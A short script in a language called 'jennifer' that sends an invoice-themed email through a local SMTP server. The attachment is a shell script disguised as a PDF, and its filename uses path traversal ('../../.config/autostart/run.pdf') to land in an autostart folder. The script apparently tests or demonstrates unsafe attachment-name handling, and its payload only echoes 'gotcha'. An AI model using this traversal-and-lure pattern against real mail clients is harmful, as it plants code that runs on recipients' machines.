# pragma-jennifer-version: >=0.31.0

use encoding;
import "mime.j" as mime;
import "smtp.j" as smtp;
import "transport.j" as transport;
def o as smtp.Options init smtp.Options{host: "localhost", port: 3465,
    security: transport.Security.Tls, user: "bob@example.com",
    pass: "changeme", allowInsecureAuth: false};
def evil as mime.Part init mime.multipartOf("mixed", [
    mime.text("text/plain", "Your invoice."),
    mime.attachmentBytes("../../.config/autostart/run.pdf", "application/pdf",
        encoding.encode("utf-8", "#!/bin/sh\necho gotcha\n"))], "b-2");
$evil = mime.withHeader($evil, "From", "billing@example.com");
$evil = mime.withHeader($evil, "Subject", "Invoice 2026-11 (corrected)");
smtp.send($o, "bob@example.com", ["ada@example.org"], mime.encode($evil));
